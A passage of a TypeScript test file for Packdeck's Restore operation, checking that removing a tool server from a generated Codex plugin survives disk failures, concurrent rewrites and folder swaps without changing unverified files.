function everyEffectIsLookedAt(trace: RouteEvent[], within: string[]): boolean {
  const inside = (place: string) => within.some((root) => place === root || place.startsWith(root + path.sep));
  let accepted = new Set<string>();
  for (const event of trace) {
    if (event.op === "look") {
      accepted = event.plain ? new Set([...accepted, ...event.places]) : new Set();
      continue;
    }
    const guarded = event.places.filter(inside);
    if (guarded.length === 0) continue;
    if (!guarded.every((place) => accepted.has(place))) return false;
    accepted = new Set();
  }
  return true;
}

test("the route order rule accepts a checked order and rejects an unchecked one", () => {
  const plugin = path.join("plugins", "pd-work");
  const staging = `${plugin}.next`;
  const within = [plugin, staging];
  const file = path.join(staging, "skills", "a.md");
  const look = (...places: string[]): RouteEvent => ({ op: "look", places, plain: true });
  const refused = (...places: string[]): RouteEvent => ({ op: "look", places, plain: false });
  const effect = (op: "read" | "change" | "cleanup" | "publish", ...places: string[]): RouteEvent => ({ op, places });
  assert.equal(everyEffectIsLookedAt([look(file), effect("read", file), look(file), effect("change", file)], within), true);
  assert.equal(everyEffectIsLookedAt([look(file), effect("change", file), effect("read", file)], within), false, "a second effect needs its own check");
  assert.equal(everyEffectIsLookedAt([refused(file), effect("change", file)], within), false, "a refused check lets nothing follow");
  assert.equal(everyEffectIsLookedAt([look(staging), effect("read", file)], within), false, "a check of the staging root does not cover a nested place");
  assert.equal(everyEffectIsLookedAt([look(plugin, staging), refused(plugin, staging), effect("publish", staging, plugin)], within), false, "a refusal withdraws an earlier acceptance");
  assert.equal(everyEffectIsLookedAt([refused(plugin, staging), look(plugin, staging), effect("cleanup", staging)], within), true, "a later accepted check lets cleanup follow");
  assert.equal(everyEffectIsLookedAt([look(staging), effect("publish", staging, plugin)], within), false, "publication needs both folders checked");
});

// Every file under a folder with its bytes, to tell a plugin left whole from one changed.
const pluginTree = (root: string): string[] => fs.existsSync(root) ? (fs.readdirSync(root, { recursive: true }) as string[]).map(String).sort().map((name) => {
  const place = path.join(root, name);
  return fs.statSync(place).isDirectory() ? `${name}/` : `${name}=${fs.readFileSync(place).toString("base64")}`;
}) : [];
// Every file under a plugin, by its name with forward slashes, with the file number it has.
const fileNumbers = (root: string) => new Map((fs.readdirSync(root, { recursive: true }) as string[]).map(String).filter((name) => fs.lstatSync(path.join(root, name)).isFile()).map((name) => [name.split(path.sep).join("/"), fs.lstatSync(path.join(root, name), { bigint: true }).ino]));
const codexVersion = (plugin: string) => (JSON.parse(fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8")) as { version: string }).version;
const recordedFiles = (home: string) => (JSON.parse(fs.readFileSync(path.join(home, "generated", "published", "pd-work.json"), "utf8")) as { files: [string, unknown[]][] }).files.map(([file]) => file).sort();

// Source: the choice that Restore changes a generated plugin only once it can verify it, and then in the plugin's own
// folder. The tool server leaves the very folder Packdeck published, files whose text stays are not rewritten, Codex's
// manifest gets the version a switch would give the same content, and Packdeck's record lists what is there after.
test("restore takes the tool server out of a generated plugin in its own folder and keeps its record of what is there", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const folder = fs.lstatSync(plugin, { bigint: true });
  const before = fileNumbers(plugin);
  const bytesBefore = new Map([...before.keys()].map((file) => [file, fs.readFileSync(path.join(plugin, ...file.split("/")))]));
  const versionBefore = codexVersion(plugin);
  assert.ok(before.has("codex-mcp.json"), "the plugin starts with its tool server written");
  const lines = engine.restore();
  assert.deepEqual(lines.filter((line) => line.includes("pd-work")), [], lines.join(String.fromCharCode(10)));
  const after = fs.lstatSync(plugin, { bigint: true });
  assert.equal(`${after.dev}:${after.ino}:${after.birthtimeNs}`, `${folder.dev}:${folder.ino}:${folder.birthtimeNs}`, "the plugin was changed in its own folder");
  assert.equal(fs.existsSync(`${plugin}.next`), false, "nothing was staged beside it");
  assert.equal(fs.existsSync(path.join(plugin, "codex-mcp.json")), false, "the tool server is out");
  assert.deepEqual(readPayload(folderSource(plugin)).declarations, []);
  const now = fileNumbers(plugin);
  for (const [file, number] of now) {
    const same = bytesBefore.get(file)?.equals(fs.readFileSync(path.join(plugin, ...file.split("/"))));
    if (same && file !== ".codex-plugin/plugin.json") assert.equal(number, before.get(file), `${file} was left as it was`);
  }
  assert.deepEqual(recordedFiles(homes.packdeck), [...now.keys()].sort(), "the record lists what is in the plugin now");
  assert.notEqual(codexVersion(plugin), versionBefore, "Codex's manifest names a new version for the new content");
  // A switch writing the same profile with no yes gives the same version for the same content.
  const restored = codexVersion(plugin);
  writeProfilePlugins(homes.packdeck, []);
  assert.equal(codexVersion(plugin), restored);
  // A second restore finds the plugin as its record says and has nothing to change or name.
  const again = engine.restore();
  assert.deepEqual(again.filter((line) => line.includes("pd-work")), [], again.join(String.fromCharCode(10)));
});

// Source: the same choice. A folder that only holds the same files as the plugin Packdeck published, such as a copy put
// at its name, or a plugin one of whose files was written again with the same bytes, is not what Packdeck published
// there: Restore leaves it as it is and names it, without advice to remove it.
for (const [what, swap] of [
  ["a copy of the plugin put at its name", (plugin: string) => {
    fs.cpSync(plugin, `${plugin}-copy`, { recursive: true });
    fs.rmSync(plugin, { recursive: true, force: true });
    fs.renameSync(`${plugin}-copy`, plugin);
  }],
  ["a plugin file written again with the same bytes", (plugin: string) => {
    const file = path.join(plugin, "plugin.json");
    const bytes = fs.readFileSync(file);
    fs.rmSync(file);
    fs.writeFileSync(file, bytes);
  }],
] as const) {
  test(`restore leaves ${what} as it is`, (t) => {
    const { engine, notes, plugin } = withRunner(t, () => {});
    const part = notes();
    engine.allowPart(part.id, part.hash);
    swap(plugin);
    const before = pluginTree(plugin);
    const lines = engine.restore();
    assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
    assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name does not match Packdeck's record of the plugin it published there)")), lines.join(String.fromCharCode(10)));
    assert.ok(!lines.some((line) => line.includes(plugin) && /\bremove\b/.test(line)), lines.join(String.fromCharCode(10)));
  });
}

// Source: review of Restore's ownership check: what it lists and reads of a plugin is bounded whatever the record says,
// and a plugin past that bound is left as it is and named, never partly changed.
for (const limit of ["entries", "bytes"] as const) {
  test(`restore leaves a plugin that holds more ${limit} than it checks`, (t) => {
    const { engine, notes, plugin } = withRunner(t, () => {});
    const part = notes();
    engine.allowPart(part.id, part.hash);
    const saved = OWNERSHIP_LIMITS[limit];
    t.after(() => {
      OWNERSHIP_LIMITS[limit] = saved;
    });
    OWNERSHIP_LIMITS[limit] = 3;
    const before = pluginTree(plugin);
    const lines = engine.restore();
    assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
    assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name holds more than Packdeck checks before it changes a plugin)")), lines.join(String.fromCharCode(10)));
  });
}

// Source: review of Restore's records: every record a Restore may leave when stopped part way is one the next Restore reads,
// so a Restore whose largest such record would hold more names than the ownership check reads changes nothing. That
// record lists each name the plugin has, each folder, and two fresh names beside each file it replaces, Codex's manifest
// included: its own, and one more for a Restore after it should this one be stopped before it records the file it made.
// So the fewest entries a rewrite needs are counted from what a Restore of the same plugin replaces elsewhere.
test("restore changes nothing when a record it may leave part way would hold more entries than it checks, and finishes at that bound", (t) => {
  const recordEntries = (home: string) => {
    const record = JSON.parse(fs.readFileSync(path.join(home, "generated", "published", "pd-work.json"), "utf8")) as { files: unknown[]; dirs: unknown[] };
    return record.files.length + record.dirs.length;
  };
  const bytesOf = (plugin: string) => new Map([...fileNumbers(plugin).keys()].map((file) => [file, fs.readFileSync(path.join(plugin, ...file.split("/")))]));
  const reference = withRunner(t, () => {});
  const referencePart = reference.notes();
  reference.engine.allowPart(referencePart.id, referencePart.hash);
  const published = bytesOf(reference.plugin);
  reference.engine.restore();
  const restored = bytesOf(reference.plugin);
  const changed = [...restored].filter(([file, bytes]) => published.has(file) && !published.get(file)!.equals(bytes)).map(([file]) => file);
  assert.ok(changed.includes(".codex-plugin/plugin.json"), "the reference Restore replaced Codex's manifest");
  const replaced = changed.length;
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const needed = recordEntries(homes.packdeck) + 2 * replaced;
  const saved = OWNERSHIP_LIMITS.entries;
  t.after(() => {
    OWNERSHIP_LIMITS.entries = saved;
  });
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const before = pluginTree(plugin);
  const recordBefore = fs.readFileSync(record);
  OWNERSHIP_LIMITS.entries = needed - 1;
  const refused = engine.restore();
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.ok(fs.readFileSync(record).equals(recordBefore), "the record was not changed");
  assert.ok(refused.some((line) => line.includes("pd-work (the folder at its name holds more than Packdeck checks before it changes a plugin)")), refused.join(String.fromCharCode(10)));
  OWNERSHIP_LIMITS.entries = needed;
  const finished = engine.restore();
  assert.deepEqual(finished.filter((line) => line.includes("pd-work")), [], finished.join(String.fromCharCode(10)));
  assert.deepEqual([...bytesOf(plugin).keys()].sort(), [...restored.keys()].sort(), "the plugin holds what the reference Restore left");
  assert.equal(fs.existsSync(path.join(plugin, "codex-mcp.json")), false, "the tool server is out");
});

// Source: the direction that a Restore stopped part way stays retryable. A failure while it changes the plugin's files,
// and one while it keeps its record before them, each leave a plugin the next Restore finishes.
for (const [what, fails] of [
  ["removing a file", (from: string) => path.basename(from) === "codex-mcp.json" ? "unlinkSync" : null],
  ["keeping its record", (from: string) => from.includes(`${path.sep}published${path.sep}pd-work.json.`) ? "renameSync" : null],
] as const) {
  test(`a restore stopped while ${what} leaves a plugin the next restore finishes`, (t) => {
    const { homes, engine, notes, plugin } = withRunner(t, () => {});
    const part = notes();
    engine.allowPart(part.id, part.hash);
    let failed = false;
    for (const name of ["unlinkSync", "renameSync"] as const) {
      const original = fs[name] as (...args: unknown[]) => unknown;
      t.mock.method(fs, name, (...args: unknown[]) => {
        if (!failed && fails(path.resolve(String(args[0]))) === name) {
          failed = true;
          throw Object.assign(new Error("the disk is busy"), { code: "EBUSY" });
        }
        return original(...args);
      });
    }
    assert.throws(() => engine.restore(), /the disk is busy/);
    assert.ok(failed);
    assert.deepEqual((fs.readdirSync(plugin, { recursive: true }) as string[]).map(String).filter((name) => name.endsWith(".restore") && !recordedFiles(homes.packdeck).includes(name.split(path.sep).join("/"))), [], "no file Packdeck made is left unrecorded");
    const lines = engine.restore();
    assert.deepEqual(lines.filter((line) => line.includes("pd-work")), [], lines.join(String.fromCharCode(10)));
    assert.equal(fs.existsSync(path.join(plugin, "codex-mcp.json")), false, "the next restore took the tool server out");
    assert.deepEqual((fs.readdirSync(plugin, { recursive: true }) as string[]).map(String).filter((name) => name.endsWith(".restore")), [], "nothing Packdeck made beside a file is left");
    assert.deepEqual(recordedFiles(homes.packdeck), [...fileNumbers(plugin).keys()].sort());
  });
}

// Source: review of the writer's record. A record vouches for a plugin only once the name it was put at leads to the very
// folder Packdeck made and held: when another folder takes the name as it is put in place, even one holding the very files
// Packdeck wrote, no record is kept for it, which is said.
test("a switch keeps no record of a plugin when the folder at its name is not the one it made", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const recordBefore = fs.readFileSync(record);
  const rename = fs.renameSync;
  const aside = `${plugin}-made`;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (path.resolve(String(from)) !== `${plugin}.next` || path.resolve(String(to)) !== plugin) return;
    // Another folder takes the name, holding the very files Packdeck made, each moved, not copied.
    rename(plugin, aside);
    fs.mkdirSync(plugin);
    for (const entry of fs.readdirSync(aside)) rename(path.join(aside, entry), path.join(plugin, entry));
  });
  const notices = writeProfilePlugins(homes.packdeck, loadApprovals(homes.packdeck));
  assert.ok(notices.some((line) => line.includes("Packdeck's generated plugin pd-work: Packdeck could not keep its record of what it published there") && line.includes("is not the folder Packdeck made")), notices.join(String.fromCharCode(10)));
  assert.ok(fs.readFileSync(record).equals(recordBefore), "no record was kept for the folder now at the name");
});

// Source: review of Restore's changes. Each change is made only while every folder from the file up to the plugin's own is
// the very folder the full check found: a folder put in the place of one the plugin holds, with the plugin's own folders and
// files moved into it, is not taken for it, and nothing in it is changed.
test("restore changes no file under a folder put in place of one the plugin holds", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const parts = path.join(plugin, "parts");
  const [alias] = fs.readdirSync(parts);
  const files = (fs.readdirSync(path.join(parts, alias), { recursive: true }) as string[]).map(String).filter((name) => fs.lstatSync(path.join(parts, alias, name)).isFile());
  assert.ok(files.length > 0, "the plugin holds the tool server's own files");
  const rename = fs.renameSync;
  let swapped = false;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    // Just after Restore's first record is put in place, and before it changes any file.
    if (swapped || !String(from).includes(`${path.sep}published${path.sep}pd-work.json.`)) return;
    swapped = true;
    const aside = path.join(path.dirname(plugin), "parts-aside");
    rename(parts, aside);
    fs.mkdirSync(parts);
    rename(path.join(aside, alias), path.join(parts, alias));
  });
  const lines = engine.restore();
  assert.ok(swapped);
  for (const name of files) assert.ok(fs.existsSync(path.join(parts, alias, name)), `${name} is still there`);
  assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name does not match Packdeck's record of the plugin it published there")), lines.join(String.fromCharCode(10)));
  assert.ok(fs.existsSync(path.join(homes.packdeck, "generated", "published", "pd-work.json")));
});

// Source: review of Restore's records. Restore puts its record in place only over the record it read: one written by
// anything else since is left as it is, and nothing in that plugin is changed, while another profile's plugin is still
// cleaned.
test("restore leaves a record changed since it read it, and the plugin with it, and still cleans the others", (t) => {
  const { homes, engine, notes, plugin, pack } = withRunner(t, () => {});
  engine.createProfile("Zed");
  engine.addToProfile("Zed", pack.id);
  engine.on("Zed");
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const zed = path.join(path.dirname(plugin), "pd-zed");
  assert.ok(fs.existsSync(path.join(zed, "codex-mcp.json")), "the second profile's plugin holds the tool server");
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const before = pluginTree(plugin);
  const open = fs.openSync;
  const write = fs.writeFileSync;
  let other: Buffer | null = null;
  t.mock.method(fs, "openSync", (file: fs.PathLike, ...rest: unknown[]) => {
    // As Restore begins its first record, another write puts a record of its own in place.
    if (other === null && String(file).startsWith(`${record}.`) && String(file).endsWith(".next")) {
      other = Buffer.concat([fs.readFileSync(record), Buffer.from(" ")]);
      write(record, other);
    }
    return (open as (...args: unknown[]) => number)(file, ...rest);
  });
  const lines = engine.restore();
  assert.ok(lines.some((line) => line.includes("pd-work (Packdeck's record of the plugin it published there is not the one Restore read") && line.includes("is not the record Packdeck read")), lines.join(String.fromCharCode(10)));
  assert.ok(other !== null && fs.readFileSync(record).equals(other), "the other record is as it was written");
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.deepEqual(fs.readdirSync(path.dirname(record)).filter((name) => name.endsWith(".next")), [], "Restore's own record was removed again");
  assert.equal(fs.existsSync(path.join(zed, "codex-mcp.json")), false, "the other profile's plugin was cleaned");
});

// Rewrites a file in place, to bytes of the same length, just after the first read Restore makes from the nth handle it
// opens on it to read; it returns whether it did.
const rewriteAsRead = (t: test.TestContext, file: string, bytes: Buffer, nth = 1) => {
  const open = fs.openSync;
  const readSync = fs.readSync;
  let watched: number | null = null;
  let opened = 0;
  let done = false;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    const reads = typeof flags === "number" && (flags & (fs.constants.O_WRONLY | fs.constants.O_RDWR | fs.constants.O_CREAT)) === 0;
    if (!done && reads && path.resolve(String(place)) === file && ++opened === nth) watched = fd;
    return fd;
  });
  t.mock.method(fs, "readSync", (fd: number, ...rest: unknown[]) => {
    const got = (readSync as (...args: unknown[]) => number)(fd, ...rest);
    if (fd === watched) {
      watched = null;
      done = true;
      fs.writeFileSync(file, bytes);
    }
    return got;
  });
  return () => done;
};

// Source: the round 86 review of Restore's checks. A file is held to the version whose bytes Restore hashed: one rewritten
// in place with bytes of the same length while Restore reads it is not taken for the file it checked, and is left as it is.
test("restore leaves a file rewritten in place while it reads it", (t) => {
  const { engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const server = path.join(plugin, "codex-mcp.json");
  const edited = Buffer.from(fs.readFileSync(server, "utf8").replace("mcpServers", "MCPServers"));
  assert.equal(edited.length, fs.statSync(server).size);
  const rewritten = rewriteAsRead(t, server, edited);
  const lines = engine.restore();
  assert.ok(rewritten());
  assert.ok(fs.readFileSync(server).equals(edited), "the rewritten file is as it was written");
  assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name does not match Packdeck's record of the plugin it published there")), lines.join(String.fromCharCode(10)));
});

// Source: the round 86 review of Restore's reads. Codex's manifest takes its version from bytes read as the version of each
// file checked: a file rewritten in place with bytes of the same length as Restore reads it for that version leaves the
// manifest as it was, and Restore names what it had changed.
test("restore leaves Codex's manifest when a file it reads for its version is rewritten in place", (t) => {
  const { engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const manifest = path.join(plugin, ".codex-plugin", "plugin.json");
  const manifestBefore = fs.readFileSync(manifest);
  const file = path.join(plugin, "plugin.json");
  const edited = Buffer.from(fs.readFileSync(file, "utf8").replace("pd-work", "PD-WORK"));
  assert.equal(edited.length, fs.statSync(file).size);
  // The first read of the file is the full check, the second the read for the version.
  const rewritten = rewriteAsRead(t, file, edited, 2);
  const lines = engine.restore();
  assert.ok(rewritten());
  assert.ok(fs.readFileSync(manifest).equals(manifestBefore), "Codex's manifest was not replaced");
  assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name does not match Packdeck's record of the plugin it published there") && line.includes("Packdeck had already removed")), lines.join(String.fromCharCode(10)));
  // A plugin Restore had changed before it refused is named as not finished, never as left as it was.
  assert.ok(lines.includes(`Packdeck did not finish rewriting or checking ${plugin}; parts of it may have been changed and it may still hold hooks or tool servers`), lines.join(String.fromCharCode(10)));
  assert.ok(!lines.some((line) => line.includes("Packdeck left that generated plugin as it is") || line.includes(`Packdeck left ${plugin} as it is`)), lines.join(String.fromCharCode(10)));
});

// Source: the round 86 review of Restore's records. Restore's record is read as one version: a record rewritten in place
// with bytes of the same length while Restore reads it is not taken for the record read, and neither it nor the plugin is
// changed.
test("restore leaves its record, and the plugin, when the record is rewritten in place as it is read", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const text = fs.readFileSync(record, "utf8");
  const edited = Buffer.from(text.replace(/\n$/, " "));
  assert.equal(edited.length, Buffer.byteLength(text));
  const before = pluginTree(plugin);
  const rewritten = rewriteAsRead(t, record, edited);
  const lines = engine.restore();
  assert.ok(rewritten());
  assert.ok(fs.readFileSync(record).equals(edited), "the rewritten record is as it was written");
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.ok(lines.some((line) => line.includes("pd-work (")), lines.join(String.fromCharCode(10)));
});

// Source: the round 86 review of Restore's cleanup. A fresh file Restore made is removed after a failed rewrite only while it
// is the file as its handle last saw it: one changed after that is left, and named apart from a file Restore made.
test("restore leaves a fresh file that changed after it wrote it, and names it as one it could not check", (t) => {
  const { engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const open = fs.openSync;
  const writeSync = fs.writeSync;
  const closeSync = fs.closeSync;
  let fresh: { fd: number; place: string } | null = null;
  let changed: string | null = null;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    if (changed === null && fresh === null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && String(place).endsWith(".restore")) fresh = { fd, place: path.resolve(String(place)) };
    return fd;
  });
  t.mock.method(fs, "writeSync", (fd: number, ...rest: unknown[]) => {
    if (fresh !== null && fd === fresh.fd) throw Object.assign(new Error("the disk is busy"), { code: "EBUSY" });
    return (writeSync as (...args: unknown[]) => number)(fd, ...rest);
  });
  t.mock.method(fs, "closeSync", (fd: number) => {
    closeSync(fd);
    if (fresh !== null && fd === fresh.fd) {
      // Something else writes to the file once Restore has closed it.
      changed = fresh.place;
      fresh = null;
      fs.appendFileSync(changed, "x");
    }
  });
  let message = "";
  try {
    engine.restore();
  } catch (error) {
    message = (error as Error).message;
  }
  assert.match(message, /the disk is busy/);
  assert.ok(changed !== null);
  const name = path.relative(plugin, changed).split(path.sep).join("/");
  assert.ok(fs.existsSync(changed), "the changed file is left");
  assert.ok(message.includes(`Packdeck left ${name} in it as it is, an entry it could not show to be the file it made there`), message);
  assert.ok(!message.includes("which it made there but could not remove"), message);
  assert.ok(!message.includes("a later Restore leaves"), message);
});

// Source: the round 86c review of Restore's cleanup. A fresh file is taken as the one Restore wrote only once every byte was
// written to it: one whose write failed part way is left as it is and named as one Restore could not check.
test("restore leaves a fresh file whose write failed part way, and names it as one it could not check", (t) => {
  const { engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const open = fs.openSync;
  const writeSync = fs.writeSync;
  let fresh: { fd: number; place: string } | null = null;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    if (fresh === null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && String(place).endsWith(".restore")) fresh = { fd, place: path.resolve(String(place)) };
    return fd;
  });
  let partial = false;
  t.mock.method(fs, "writeSync", (fd: number, buffer: Buffer, offset: number, length: number, ...rest: unknown[]) => {
    if (fresh !== null && fd === fresh.fd && !partial) {
      // Half of the bytes reach the file before the disk fails.
      partial = true;
      (writeSync as (...args: unknown[]) => number)(fd, buffer, offset, Math.max(1, Math.floor(length / 2)), ...rest);
      throw Object.assign(new Error("the disk is busy"), { code: "EBUSY" });
    }
    return (writeSync as (...args: unknown[]) => number)(fd, buffer, offset, length, ...rest);
  });
  let message = "";
  try {
    engine.restore();
  } catch (error) {
    message = (error as Error).message;
  }
  assert.match(message, /the disk is busy/);
  assert.ok(fresh !== null && partial);
  const { place } = fresh as { fd: number; place: string };
  const name = path.relative(plugin, place).split(path.sep).join("/");
  assert.ok(fs.existsSync(place), "the partly written file is left");
  assert.ok(message.includes(`Packdeck left ${name} in it as it is, an entry it could not show to be the file it made there`), message);
});

// Source: the round 86c review of Restore's cleanup. A fresh file Restore cannot look at once it made it is still closed,
// left as it is and named.
test("restore closes and names a fresh file it could not look at once it made it", (t) => {
  const { engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const open = fs.openSync;
  const fstat = fs.fstatSync;
  const close = fs.closeSync;
  let fresh: { fd: number; place: string } | null = null;
  let looked = false;
  let closed = false;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    if (fresh === null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && String(place).endsWith(".restore")) fresh = { fd, place: path.resolve(String(place)) };
    return fd;
  });
  t.mock.method(fs, "fstatSync", (fd: number, ...rest: unknown[]) => {
    if (fresh !== null && fd === fresh.fd && !looked) {
      looked = true;
      throw Object.assign(new Error("the disk could not be read"), { code: "EIO" });
    }
    return (fstat as (...args: unknown[]) => unknown)(fd, ...rest);
  });
  t.mock.method(fs, "closeSync", (fd: number) => {
    if (fresh !== null && fd === fresh.fd) closed = true;
    return close(fd);
  });
  let message = "";
  try {
    engine.restore();
  } catch (error) {
    message = (error as Error).message;
  }
  assert.match(message, /the disk could not be read/);
  assert.ok(looked);
  assert.ok(closed, "the fresh file's handle was closed");
  const { place } = fresh as unknown as { fd: number; place: string };
  const name = path.relative(plugin, place).split(path.sep).join("/");
  assert.ok(fs.existsSync(place), "the fresh file is left");
  assert.ok(message.includes(`Packdeck left ${name} in it as it is, an entry it could not show to be the file it made there`), message);
});

// Source: the round 86c review of Restore's records. A fresh record that changed after Packdeck wrote it, in its bytes or
// only in its permissions, is neither put in place nor removed: it is left as it is and named, and the plugin with it.
for (const [what, change] of [
  ["", (place: string) => fs.appendFileSync(place, " ")],
  [" in its permissions", (place: string) => fs.chmodSync(place, 0o444)],
] as const) test(`restore leaves a fresh record that changed${what} after it wrote it, and names it`, (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const published = path.join(homes.packdeck, "generated", "published");
  const open = fs.openSync;
  const close = fs.closeSync;
  let fresh: { fd: number; place: string } | null = null;
  let changed: string | null = null;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    if (changed === null && fresh === null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && path.resolve(String(place)).startsWith(path.join(published, "pd-work.json.")) && String(place).endsWith(".next")) fresh = { fd, place: path.resolve(String(place)) };
    return fd;
  });
  t.mock.method(fs, "closeSync", (fd: number) => {
    close(fd);
    if (fresh !== null && fd === fresh.fd) {
      // Something else changes the fresh record once Packdeck has closed it.
      changed = fresh.place;
      fresh = null;
      change(changed);
      const left = changed;
      t.after(() => {
        if (fs.existsSync(left)) fs.chmodSync(left, 0o644);
      });
    }
  });
  const before = pluginTree(plugin);
  const lines = engine.restore();
  assert.ok(changed !== null);
  assert.ok(fs.existsSync(changed), "the changed fresh record is left");
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.ok(lines.some((line) => line.includes("pd-work (Packdeck's record of the plugin it published there is not the one Restore read") && line.includes(`Packdeck left ${changed} as it is, the record it began there`)), lines.join(String.fromCharCode(10)));
});

// Source: the round 86c review of Restore's records. A record is taken as saved only as the very bytes Packdeck wrote: one
// rewritten in place as it is put in place is not, and the plugin is left as it is.
test("restore leaves the plugin when its record is rewritten in place as it is put in place", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const rename = fs.renameSync;
  let edited: Buffer | null = null;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (edited === null && path.resolve(String(to)) === record) {
      // Something else rewrites the record with bytes of the same length just as it is put in place.
      const text = fs.readFileSync(record, "utf8");
      edited = Buffer.from(text.replace(/\n$/, " "));
      fs.writeFileSync(record, edited);
    }
  });
  const before = pluginTree(plugin);
  const lines = engine.restore();
  assert.ok(edited !== null);
  assert.ok(fs.readFileSync(record).equals(edited as unknown as Buffer), "the rewritten record is as it was written");
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.ok(lines.some((line) => line.includes("pd-work (Packdeck's record of the plugin it published there is not the one Restore read")), lines.join(String.fromCharCode(10)));
});

// Source: the round 86d review of Restore's records. A record whose permissions change just as it is put in place is not
// taken as the one Packdeck wrote, and the plugin is left as it is.
test("restore leaves the plugin when its record's permissions change as it is put in place", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const rename = fs.renameSync;
  let changed = false;
  t.after(() => {
    if (fs.existsSync(record)) fs.chmodSync(record, 0o644);
  });
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (!changed && path.resolve(String(to)) === record) {
      changed = true;
      fs.chmodSync(record, 0o444);
    }
  });
  const before = pluginTree(plugin);
  const lines = engine.restore();
  assert.ok(changed);
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.ok(lines.some((line) => line.includes("pd-work (Packdeck's record of the plugin it published there is not the one Restore read")), lines.join(String.fromCharCode(10)));
});

// Source: the round 86d review of Restore's records. A fresh record rewritten with other bytes of the same length before
// Packdeck's handle last looks at it is neither put in place nor removed: it is left as it is and named, and so is the plugin.
test("restore leaves a fresh record rewritten while it was written, and names it", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const published = path.join(homes.packdeck, "generated", "published");
  const record = path.join(published, "pd-work.json");
  const recordBefore = fs.readFileSync(record);
  const open = fs.openSync;
  const fstat = fs.fstatSync;
  let fresh: { fd: number; place: string; looks: number } | null = null;
  let rewritten: string | null = null;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    if (rewritten === null && fresh === null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && path.resolve(String(place)).startsWith(`${record}.`) && String(place).endsWith(".next")) fresh = { fd, place: path.resolve(String(place)), looks: 0 };
    return fd;
  });
  t.mock.method(fs, "fstatSync", (fd: number, ...rest: unknown[]) => {
    if (fresh !== null && fd === fresh.fd && ++fresh.looks === 2) {
      // Just before Packdeck's handle takes its last look, something else rewrites the record's first byte in place.
      const bytes = fs.readFileSync(fresh.place);
      bytes[0] = bytes[0] === 0x7b ? 0x20 : 0x7b;
      fs.writeFileSync(fresh.place, bytes);
      rewritten = fresh.place;
      fresh = null;
    }
